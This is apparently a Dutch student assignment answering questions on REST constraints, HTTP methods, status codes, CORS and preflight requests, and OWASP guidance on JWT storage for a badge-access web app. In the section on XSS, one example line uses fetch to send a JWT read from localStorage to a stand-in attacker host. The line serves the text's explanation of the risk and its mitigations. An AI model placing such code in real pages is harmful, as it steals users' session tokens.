# Vraag 1

## REST
REST komt van de informaticus Roy Fielding. Het staat voor Representational State Transfer. Het bestaat sinds het jaar 2000 en het ontstond uit zijn proefschrift.

## Constraints

### 1. Client-server
De backend staat volledig los in api/ (app.js, database.js) en levert uitsluitend JSON-data.
De Angular-frontend (app/) heeft geen directe databasetoegang en communiceert alleen via fetch() in api.ts.
Dezelfde API bedient naast de webapp ook een tweede, volledig aparte client: fysieke entry point scanners via scanner.routes.js (POST /api/scanner/verify en GET /api/scanner/rooms/:roomId/authorized-badges).

### 2. Stateless
De Express-server gebruikt geen server-side sessies of sessiecookies.
Bij POST /api/auth/login in auth.routes.js geeft de API een JWT-token terug.
Bij elk volgend verzoek stuurt de client dat token opnieuw mee via de header Authorization: Bearer <token> (of voor fysieke scanners via X-Scanner-Key).
De middleware authenticate in auth.js verifieert bij elk binnenkomend request opnieuw het token en de rol, zonder eerdere requests te onthouden.

### 3. Uniform Interface
Standaard HTTP-methodes (bv. in badgeowners.routes.js en companies.routes.js):
GET → opvragen (read-only)
POST → nieuwe resource aanmaken
PUT → volledige resource bijwerken
PATCH → gedeeltelijke update (PATCH /api/badgeowners/:id/status)
DELETE → resource verwijderen
Consistente JSON & HTTP-statuscodes: alle in- en output is JSON (express.json() / res.json(...)) met semantische statuscodes zoals 200 (OK), 201 (Created), 400 (validatie-/bedrijfsregelfout), 401 (niet geauthenticeerd), 403 (geen rechten / andere company), 404 (niet gevonden) en 409 (conflict, bv. dubbel e-mailadres of gekoppelde afhankelijkheden).

## GraphQL
In dit project zou GraphQL wel van pas kunnen komen. Je krijgt uit je queries precies de informatie die je vraagt en nodig hebt zonder overige velden of meerdere verzoeken te moeten doen. De clients communiceren via één API-endpoint en dankzij het schema dat beschreven is op de server kan de client direct weten welke data en types er bestaan.



# Vraag 2

## HTTP-methodes
Alleen de GET methode is safe. Die is read-only en kan geen data wijzigen of de serverstatus wijzigen.
Post, Put, Patch en Delete zijn niet safe. Deze zijn wel in staat om data te wijzigen op de server.

Idempotent betekend dat wanneer je hetzelfde request één keer of meerdere keren na elkaar verstuurd, het dezelfde eindtoestand op de server oplevert.

### Voorbeeld
Stel dat dezelfde DELETE /api/badgeowners/usr-bo-sara (badgeowners.routes.js) twee keer na elkaar binnenkomt:

1e keer: De API vindt Sara, verwijdert haar record (en via ON DELETE CASCADE in MySQL ook haar badge en ruimtetoegang) en stuurt 200 OK terug ({ "message": "Badgeowner verwijderd.", "id": "usr-bo-sara" }).
2e keer: De API zoekt usr-bo-sara, vindt niets meer en stuurt 404 Not Found terug ({ "error": "Badgeowner niet gevonden." }).

## Status codes
401 (Wie ben je?) betekend dat je niet geauthenticeerd bent en 403 ("Ik weet wie je bent, maar je hebt geen rechten") betekend dat je geen rechten hebt tot hetgeen dat je wilt bereiken.
200 (Geslaagd, met data in de body) is een OK status, 201 (nieuwe resource) is een status dat iets aangemaakt is en 204 (Geslaagd, bewust zonder response body) betekend 'no content' en de server stuurt geen data terug.



# Vraag 3

## CORS vs. Insomnia
CORS is een browserbeveiliging op basis van de *Same-Origin Policy*. Een origin bestaat uit protocol, host en poort. Omdat `http://localhost:4200` en `http://localhost:3000` een verschillende poort hebben, ziet de browser dit als *cross-origin* en blokkeert het lezen van de response zonder expliciete toestemming (`Access-Control-Allow-Origin`). Insomnia is geen browser, handhaaft deze regel niet en toont het antwoord dus direct.

## Preflight-request
Een preflight is een automatisch `OPTIONS`-request dat de browser vóór het echte request stuurt om aan de server te vragen of de origin, HTTP-methode en headers toegestaan zijn. Alleen zogenaamde *simple requests* slaan dit over. Bij een `PATCH` met een `Authorization`-header (en `Content-Type: application/json`) stuurt de browser altijd een preflight, omdat `PATCH` geen simple methode is en `Authorization` en `application/json` niet tot de standaard safelisted headers behoren.

## Oplossingen in dev & keuze voor productie
Tijdens ontwikkeling los je dit op door (1) CORS-headers toe te voegen op Express (`cors`-middleware met `CORS_ORIGIN`) of (2) een Angular dev-proxy (`proxy.conf.json`) te gebruiken met relatieve `/api`-paden zodat alles voor de browser *same-origin* blijft. Als frontend en API later op hetzelfde domein draaien, kies je voor de **proxy-aanpak met relatieve paden**: in productie is alles dan vanzelf same-origin, blijft je Angular-code ongewijzigd, voorkom je extra preflight-requests en hoef je geen cross-origin toegang op je API open te zetten.



# Vraag 4

## Wat OWASP zegt  
OWASP raadt in de *HTML5 Security*-, *Session Management*- en *JWT Cheat Sheets* **sterk af** om gevoelige tokens zoals JWT's in `localStorage` (of `sessionStorage`) te bewaren. De reden: webstorage is rechtstreeks leesbaar voor álle JavaScript die binnen dezelfde origin draait.

## Welke aanval en hoe wordt het token gestolen?
Het grote risico is **XSS (Cross-Site Scripting)**. Als een aanvaller JavaScript kan injecteren in je app — bijvoorbeeld via ongesanitized gebruikersinvoer, een gecompromitteerd npm-pakket of een kwaadaardig third-party script — kan hij met één regel code het token uitlezen en naar zijn eigen server sturen:
```js
fetch('https://aanvaller.example/steal?token=' + localStorage.getItem('jwt'));
```
Zodra het JWT is buitgemaakt, kan de aanvaller zich vanaf elk toestel voordoen als die gebruiker totdat het token verloopt.

## Het alternatief: een `HttpOnly`-cookie
In plaats van webstorage plaatst de backend het JWT in een cookie met `HttpOnly` (niet leesbaar via `document.cookie` of JavaScript) en `Secure` (alleen via HTTPS). Bij een XSS-aanval kan een script het token dan niet meer rechtstreeks stelen en exfiltreren.

## Welk nieuw risico ontstaat er dan?
**CSRF (Cross-Site Request Forgery).** Omdat browsers cookies **automatisch** meesturen bij elk request naar het bijhorende domein, kan een kwaadaardige externe website een ingelogde gebruiker ongemerkt een actie laten uitvoeren op jouw API (bv. een badge blokkeren) waarbij de browser de geldige sessiecookie vanzelf meestuurt.  
Dat dek je af door **`SameSite=Strict`** (of `Lax`) op de cookie te zetten, eventueel aangevuld met een **anti-CSRF-token** en controle op de `Origin`-header.